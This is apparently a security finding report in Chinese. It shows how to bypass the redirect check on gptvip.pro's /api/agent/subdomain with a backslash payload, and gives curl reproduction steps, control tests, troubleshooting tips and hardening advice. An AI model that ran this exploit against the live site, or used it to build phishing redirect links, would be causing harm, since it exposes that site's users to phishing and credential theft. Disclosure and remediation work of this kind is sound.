# gptvip.pro /api/agent/subdomain?next= 反斜杠绕过 → 任意域开放重定向

## 一句话
`next` 只做 `http://` / `https://` / `//` 的**字符串前缀黑名单**，没有做路径规范化；
`next=/\evil.example.com` 逃过黑名单并原样写进 307 的 `Location`，浏览器再把 `/\` 归一化成 `//` → 跨域跳转。

## 适用面 / 指纹
- 典型是**子域归一化跳转器**：任何名单外的 `*.主域` 子域都会 307 到 `<主域>/api/agent/subdomain?next=%2F<原路径>`。
- 响应特征：`HTTP/2 307`、`content-length: 0`、`x-matched-path: /api/agent/subdomain`（Next/Vercel 风格边缘）。
- 通用判据：某个 `next` / `redirect` / `return` / `url` 参数被原样回写进 `Location` 头，且拦截逻辑是"看开头是不是 http(s):// 或 //"。

## 前置条件
1. 零凭据、零 Cookie、零 Referer，匿名即可。
2. **必须直连**：`curl --noproxy '*'`。该目标经平台代理会 TLS 握手失败（curl 返回 000），是最常见的假阴性来源。
3. 反斜杠要**原样**发出：bash 双引号内写 `next=/\evil.example.com`（保留单个反斜杠）。
4. 只对"已存在的主域可达 host + 该路由"发请求；用 `static.<主域>` 这类主域别名最稳（主域本身也通）。

## 复现步骤（先对照，后打）

### 0) 基线：确认这是子域归一化跳转器
```bash
curl -sS -k --noproxy '*' -m 15 -D- "https://static.gptvip.pro/api/agent/subdomain"
# 期望：HTTP/2 307 / location: https://gptvip.pro/ / x-matched-path: /api/agent/subdomain
```

### 1) 正常功能：next 是站内相对路径
```bash
curl -sS -k --noproxy '*' -D- "https://static.gptvip.pro/api/agent/subdomain?next=/admin"
# 期望：307 / location: https://gptvip.pro/admin   ← 证明白名单内只许站内路径
```

### 2) 阴性对照：绝对 URL 与协议相对 URL 被拦
```bash
curl -sS -k --noproxy '*' -D- "https://static.gptvip.pro/api/agent/subdomain?next=https://evil.example.com/"
# 期望：307 / location: https://gptvip.pro/       ← 绝对 URL 被拦（http(s):// 前缀匹配）

curl -sS -k --noproxy '*' -D- "https://static.gptvip.pro/api/agent/subdomain?next=//evil.example.com"
# 期望：307 / location: https://gptvip.pro/       ← 协议相对 URL 被拦（// 前缀匹配）
```

### 3) 漏洞证明：反斜杠绕过
```bash
curl -sS -k --noproxy '*' -m 15 -D- \
  "https://static.gptvip.pro/api/agent/subdomain?next=/\evil.example.com"
```
期望原始响应：
```
HTTP/2 307
location: https://evil.example.com/
x-matched-path: /api/agent/subdomain
content-length: 0
```

## 判定
同时满足以下三点才算成立：
1. 反斜杠形式返回 **307 且 Location 指向外部域**（不是回落主域）；
2. `next=/admin` 仍正常站内跳转（说明不是把整条路由废掉）；
3. `next=https://...` 与 `next=//...` 被拦（说明防护确实是前缀黑名单，绕过点就在"未规范化"）。

只测 ①②③ 中的绝对 URL 形式会得到"已修复"的错误结论——这就是本条的阴性对照价值。

## 失败时的常见原因（按概率排序）
- **shell 吃掉了反斜杠**：写成 `next=/evil.example.com` 就变成站内相对路径，Location 会是 `https://gptvip.pro/evil.example.com/`。检查最终 URL 中确有 `\`。
- **用了 `-G --data-urlencode`** 或某些 HTTP 客户端自动编码：`\` 变成 `%5C`，本环境未验证 `%5C` 是否同样生效，先按原样裸发。
- **走了平台代理 / 系统代理**：TLS 000 或拿到代理页，必须 `--noproxy '*'`（python 用 `trust_env=False` / `ProxyHandler({})`）。
- **打了主域但路由不存在**：换部署别名（如 `static.<主域>`）或先按第 0 步确认 `x-matched-path` 回显。
- **加了 `-L`**：curl 自动跟随，看不到 307 原始头；一律用 `-D- -o /dev/null` 看响应头。

## 影响面（判据，不是臆测）
- 该路由是应用对**未登记域名**的统一入口（名单外 `*.gptvip.pro` 全部 307 到 `<host>/api/agent/subdomain?next=%2F`），因此链接可以长得像受害域名下的合法 URL，落点完全由 `next` 决定。
- 可用于以真实主域为掩护投递钓鱼 / 凭据获取 / 恶意下载链接（medium，需用户交互）。

## 加固建议
`next` 只接受以单个 `/` 开头、且经 URL 规范化（拒绝 `\`、`/\`、`%5c`、连续 `/`、`.`/`..` 段）后的相对路径；或改为"只允许白名单内的站内路径 + 服务端拼接前做规范化并二次校验 origin"。